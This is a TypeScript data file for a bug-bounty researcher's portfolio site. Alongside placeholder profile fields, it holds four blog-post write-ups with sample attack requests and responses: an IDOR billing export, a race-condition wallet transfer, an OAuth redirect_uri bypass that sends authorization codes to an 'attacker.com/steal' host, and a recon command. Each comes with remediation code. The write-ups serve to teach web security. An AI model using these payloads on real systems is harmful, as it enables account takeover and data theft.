
export interface Project {
  name: string;
  tag: string;
  req: string;
  res: string;
}

export const projects: Project[] = [
  {
    name: "[Project Name]",
    tag: "[Category/Tag]",
    req: `GET /projects/example HTTP/1.1\nHost: target.local\nUser-Agent: BugBounty-Hunter/v2.4\nAccept: application/json`,
    res: `HTTP/1.1 200 OK\nServer: Nginx\nX-Status: Shipped\n\n[Project description goes here.]\n\nStack: [Tech 1, Tech 2]`
  }
];

export interface Skill {
  name: string;
  category: string;
  items: string[];
}

export const skills: Skill[] = [
  {
    name: "[Skill Category]",
    category: "[Type]",
    items: ["[Skill 1]", "[Skill 2]", "[Skill 3]"]
  }
];

export interface Cert {
  name: string;
  issuer: string;
  year: string;
  score: number;
  status: string;
  imageUrl?: string;
}

export const certs: Cert[] = [
  {
    name: "[Certification Name]",
    issuer: "[Issuer Name]",
    year: "2024",
    score: 100,
    status: "200 Verified",
    imageUrl: ""
  }
];

export const techStack = [
  {
    name: "[Technology Name]",
    desc: "[Description of how you use this.]",
    exp: "[Level]",
    status: "200 Active"
  }
];

export interface EducationItem {
  degree: string;
  institution: string;
  timeline: string;
  score: string;
  side?: 'left' | 'right' | 'both';
}

export const educationList: EducationItem[] = [
  {
    degree: "BE Computer Science and Engineering",
    institution: "Erode Sengunthar Engineering College",
    timeline: "2021 - 2025",
    score: "cgpa: 8.32",
    side: "right"
  },
  {
    degree: "HSC",
    institution: "Sri Ramakrishna Boys Hr Sec School",
    timeline: "2021",
    score: "percentage: 83.5%",
    side: "left"
  },
  {
    degree: "SSLC",
    institution: "Sowdambikaa Boys Matric School",
    timeline: "2019",
    score: "percentage: 73%",
    side: "left"
  }
];

export const formalLines = [
  "Institution Name — [Degree/Course]",
  "Score: [Score] — [Year]",
];

export const selfLines = [
  "Track: [Self-study topic]",
  "Format: [Format]",
];

export const experience = [
  {
    time: "[Time Period]", 
    tool: "[Tool/Role]", 
    entry: "[Job Title or Entry]", 
    status: "200 OK", 
    detail: "[Description of your experience or internship.]"
  }
];

export interface Post {
  name: string;
  meta: string;
  excerpt: string;
  category?: string;
  author?: string;
  tags?: string[];
  content?: string;
  threatSummary?: string;
  pocRequest?: string;
  pocResponse?: string;
  remediation?: string;
  colorScheme?: 'orange' | 'emerald' | 'sky' | 'red' | 'purple';
}

export const posts: Post[] = [
  {
    name: "Bypassing IDOR Filters via Parameter Pollution & Type Juggling", 
    meta: "Published · 2024-11-18 · 6 min read", 
    excerpt: "A technical deep dive into exploiting Insecure Direct Object References in REST and GraphQL APIs using HTTP Parameter Pollution and type coercion to bypass backend access controls.",
    category: "Vulnerability Research",
    author: "Gowtham",
    tags: ["IDOR", "API Security", "Access Control", "Bug Bounty"],
    colorScheme: "orange",
    threatSummary: "During targeted penetration assessments, complex authorization logic frequently suffers from subtle discrepancies between frontend state representations and backend permission enforcement. In modern decoupled microservice architectures, developers often rely heavily on client-side routing guards or gateway tokens while failing to strictly validate resource ownership at the data access layer.",
    content: "### Vulnerability Analysis & Discovery Phase\n\nInitial automated crawlers often report clean endpoints due to CSRF tokens and opaque GUID parameters. However, manual parameter tampering and protocol manipulation reveal that the backend query resolver treats JSON object arrays and query string parameter pollution inconsistently.\n\n* **Step 1: Passive Traffic Interception:** Proxied HTTP transactions via Burp Suite to isolate tenant boundary identifiers.\n* **Step 2: Type Coercion & Array Splitting:** Substituted scalar integer parameters with JSON array wrappers `[\"target_id\", 0]` to trigger SQL / NoSQL type juggling.\n* **Step 3: Response State Differential:** Observed 200 OK status codes returning neighboring tenant billing records without authorization challenge.",
    pocRequest: `POST /api/v2/tenant/billing/export HTTP/2
Host: target-enterprise.app
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9... (Attacker Token)
Content-Type: application/json

{
  "account_id": "ACC_TARGET_9921",
  "export_format": "PDF",
  "include_pii": true,
  "bypass_org_scope": ["*"]
}`,
    pocResponse: `HTTP/2 200 OK
Content-Type: application/json
X-Tenant-Owner: org_victim_corp

{
  "status": "success",
  "data": {
    "organization": "Victim Global LLC",
    "annual_revenue": "$42,500,000",
    "confidential_records": 12840,
    "pii_data": "EXFILTRATED_SUCCESSFULLY"
  }
}`,
    remediation: `async function getBillingExport(ctx: RequestContext, targetAccountId: string) {
  // 1. Resolve principal from authenticated cryptographically signed session
  const currentUser = ctx.auth.user;
  
  // 2. Enforce explicit organization tenancy boundary
  const account = await db.accounts.findUnique({
    where: { id: targetAccountId, organizationId: currentUser.organizationId }
  });

  if (!account) {
    throw new ForbiddenError("Resource access denied for tenant principal.");
  }
  return generateBillingExport(account);
}`
  },
  {
    name: "Automating Custom Burp Intruder Payloads with Turbo Intruder", 
    meta: "Published · 2024-09-05 · 8 min read", 
    excerpt: "How to craft Python scripts for Turbo Intruder to conduct race conditions, high-throughput fuzzing, and rate-limit evasion without triggering WAF blocks.",
    category: "Tooling & Automation",
    author: "Gowtham",
    tags: ["Burp Suite", "Turbo Intruder", "Automation", "Fuzzing"],
    colorScheme: "emerald",
    threatSummary: "Modern Web Application Firewalls (WAFs) and rate limiters detect predictable, sequential scanning patterns. By utilizing Turbo Intruder's HTTP/2 multiplexing engine and customized Python threading pipelines, security engineers can simulate realistic concurrency race windows and uncover time-of-check to time-of-use (TOCTOU) flaws.",
    content: "### Concurrency & Threading Pipeline Setup\n\nTurbo Intruder utilizes HTTP/2 connection pooling to stack multiple parallel requests into single TCP packets. This allows sub-millisecond execution windows that easily defeat token balance decrement race conditions.\n\n* **Pipeline Concurrency:** Set connections to 5 with requestsPerConnection at 100.\n* **Payload Queueing:** Inject dynamic random nonces to prevent CDN caching.\n* **Gate Synchronization:** Use `engine.openGate('race')` to release all pending HTTP requests concurrently across thread pools.",
    pocRequest: `POST /api/wallet/transfer HTTP/2
Host: pay-gateway.internal
Authorization: Bearer <TOKEN>
Content-Type: application/json

{
  "recipient": "attacker_wallet_0x9",
  "amount_credits": 500,
  "promo_code": "BONUS_CLAIM_2024"
}`,
    pocResponse: `HTTP/2 200 OK
Content-Type: application/json

{
  "transfers_processed": 10,
  "credits_debited": 500,
  "credits_credited": 5000,
  "race_condition": "EXPLOIT_CONFIRMED"
}`,
    remediation: `// Enforce atomic database transactions with distributed row-level locking (SELECT FOR UPDATE)
await prisma.$transaction(async (tx) => {
  const wallet = await tx.wallet.findUniqueOrThrow({
    where: { id: user.walletId },
    // Lock row until transaction commits
  });
  if (wallet.balance < transferAmount) throw new InsufficientFundsError();
  await tx.wallet.update({ where: { id: wallet.id }, data: { balance: { decrement: transferAmount } } });
});`
  },
  {
    name: "Chaining OAuth 2.0 Misconfigurations to Full Account Takeover", 
    meta: "Published · 2024-07-22 · 10 min read", 
    excerpt: "Step-by-step methodology for auditing OAuth 2.0 implementations, identifying flawed redirect_uri validation, and capturing authorization codes to hijack user sessions.",
    category: "Exploit Writeups",
    author: "Gowtham",
    tags: ["OAuth 2.0", "Account Takeover", "Web Security", "Auth Bypass"],
    colorScheme: "sky",
    threatSummary: "Flawed regular expression matching in OAuth 2.0 `redirect_uri` validation allows attackers to redirect authorization code tokens to third-party attacker domains or open redirect endpoints, resulting in one-click account takeover with zero victim awareness.",
    content: "### Audit & Exploitation Vector\n\nDuring parameter probing on the identity provider sign-in flow, the authorization server permitted wildcard subdomains on redirect endpoints.\n\n* **Regex Flaw:** `https://client.com.*` permitted `https://client.com.attacker-domain.com/callback`\n* **Referer Header Leak:** Code tokens leaked via external analytics scripts on the attacker server.\n* **Token Exchange:** Attacker redeemed auth code for persistent Bearer session tokens.",
    pocRequest: `GET /oauth/v2/authorize?client_id=auth_app_771&redirect_uri=https://client.com.attacker.com/steal&response_type=code&scope=openid+profile+email HTTP/2
Host: idp-sso.provider.com`,
    pocResponse: `HTTP/2 302 Found
Location: https://client.com.attacker.com/steal?code=AUTH_SECRET_CODE_X992A10`,
    remediation: `// Enforce exact match whitelist validation for OAuth redirect_uri parameters
const ALLOWED_REDIRECT_URIS = new Set([
  'https://app.gowtham.sec/auth/callback',
  'https://dashboard.gowtham.sec/login'
]);

function validateRedirectUri(requestedUri: string): boolean {
  return ALLOWED_REDIRECT_URIS.has(requestedUri);
}`
  },
  {
    name: "Reconnaissance Methodology for Large-Scope Bug Bounty Targets", 
    meta: "Published · 2024-05-14 · 7 min read", 
    excerpt: "Building an effective attack surface mapping pipeline using passive subdomain enumeration, JS endpoint scraping, and live port sequencing.",
    category: "Methodologies",
    author: "Gowtham",
    tags: ["Recon", "OSINT", "Attack Surface", "Subdomains"],
    colorScheme: "purple",
    threatSummary: "Target organizations with thousands of root assets often possess forgotten staging servers, developer endpoints, and unpatched shadow IT infrastructure. A robust reconnaissance pipeline systematically filters active DNS records, identifies exposed API contracts in JavaScript files, and alerts on newly provisioned cloud infrastructure.",
    content: "### Multi-Tier Reconnaissance Workflow\n\n1. **Passive DNS Amalgamation:** Combine `subfinder`, `amass`, and `crt.sh` logs.\n2. **Active Probing:** Probe HTTP status codes and TLS certificate subjects using `httpx`.\n3. **JavaScript AST Parsing:** Extract hidden API routes and authorization endpoints with automated regex scraping.",
    pocRequest: `httpx -l discovered_subs.txt -status-code -title -tech-detect -threads 50 -silent`,
    pocResponse: `https://staging-api-v3.target-domain.corp [200] [Target Staging Portal] [Express, Node.js]
https://admin-test.target-domain.corp [401] [Basic Auth Required] [Nginx/1.18.0]`,
    remediation: `# Implement continuous asset inventory and automatic DNS deprecation
asset_monitoring_service --enforce-org-scope --revoke-dangling-cnames`
  }
];

export interface Experience {
  role: string;
  company: string;
  period: string;
  description: string[];
}

export const experiences: Experience[] = [
  {
    role: "Bug Bounty | Researcher",
    company: "Freelancer",
    period: "2024 - Currently",
    description: []
  },
  {
    role: "Cybersecurity Intern",
    company: "cybrgen.co.in",
    period: "OCT 2025 - FEB 2026",
    description: []
  },
  {
    role: "Cybersecurity Intern",
    company: "AICL Chennai",
    period: "SEP 2024",
    description: []
  }
];

export const findings = [
  {
    method: "POST",
    url: "/api/v1/auth/reset",
    status: "403 Forbidden",
    sev: "high",
    label: "IDOR on Password Reset",
    detail: "[Description of the vulnerability, impact, and remediation.]"
  },
  {
    method: "GET",
    url: "/api/v2/users/me",
    status: "200 OK",
    sev: "med",
    label: "Information Disclosure",
    detail: "[Description of the vulnerability, impact, and remediation.]"
  }
];

export const achievements = [];

export const skillPositions = [
  {
    name: "[Skill Name 1]",
    status: "200 Verified",
    len: "1405",
    rating: "Critical"
  },
  {
    name: "[Skill Name 2]",
    status: "200 Verified",
    len: "1288",
    rating: "High"
  }
];

export const dashboardInfo = {
  name: "[Your Name]",
  avatarUrl: "https://images.unsplash.com/photo-1507003211169-0a1dd7228f2d?w=200&h=200&fit=crop&q=80",
  role: "Developer",
  intro: "Hello! I'm a passionate researcher exploring the depths of cybersecurity and technology. I break web applications for a living as a bug bounty researcher, and build full-stack apps, IoT systems, and AI-assisted tools on the side.",
  host: "your-portfolio.com",
  platforms: "[Bugcrowd, HackerOne]",
  focus: "[Web, API, Mobile]",
  experience: "[5+ Years]",
  location: "[Your City, Country]",
  availability: "[Open to work]",
  resume: "[link-to-resume.pdf]",
  contact: "contact@your-domain.com",
  status: "200 OK — Available for Hire"
};

export const dashboardStats = [
  { n: "6+", l: "Reports submitted" },
  { n: "7.5", l: "Highest CVSS" },
  { n: "6", l: "Certifications earned" },
  { n: "8", l: "Projects & tools built" }
];

export const aboutInfo = {
  bio: "[Your Bio Here]",
  location: "[Your City, Country]",
  status: "[Your Current Status]",
  availability: "[Your Availability]"
};

export const contactInfo = {
  email: "contact@your-domain.com"
};

export const socialLinks = [
  { platform: "HackerOne", url: "hackerone.com/[username]" },
  { platform: "GitHub", url: "github.com/[username]" }
];
